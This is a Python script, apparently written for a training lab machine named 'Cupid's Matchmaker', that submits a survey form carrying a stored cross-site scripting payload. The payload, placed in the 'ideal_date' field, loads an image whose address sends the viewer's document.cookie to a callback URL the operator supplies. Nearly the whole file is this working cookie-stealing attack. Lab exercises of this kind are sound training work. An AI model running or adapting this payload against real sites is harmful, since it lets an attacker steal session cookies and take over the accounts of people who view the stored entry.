#!/usr/bin/env python3
"""Send a stored-XSS test survey to the Cupid's Matchmaker lab."""

import argparse
from urllib.parse import urlencode
from urllib.request import Request, urlopen


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("target", help="URL da Lab Machine, incluindo a porta 5000")
    parser.add_argument("callback", help="URL do receptor no IP VPN da sua Kali")
    args = parser.parse_args()

    payload = (
        "<script>new Image().src='"
        + args.callback.rstrip("/")
        + "/?c='+encodeURIComponent(document.cookie)</script>"
    )
    fields = {
        "name": "LabTester",
        "age": "25",
        "gender": "Male",
        "seeking": "Any",
        "ideal_date": payload,
        "describe_yourself": "Curious",
        "looking_for": "Kind person",
        "dealbreakers": "None",
    }
    request = Request(
        args.target.rstrip("/") + "/survey",
        data=urlencode(fields).encode(),
        method="POST",
    )
    with urlopen(request, timeout=10) as response:
        print("HTTP:", response.status)
        print("Página final:", response.url)


if __name__ == "__main__":
    main()
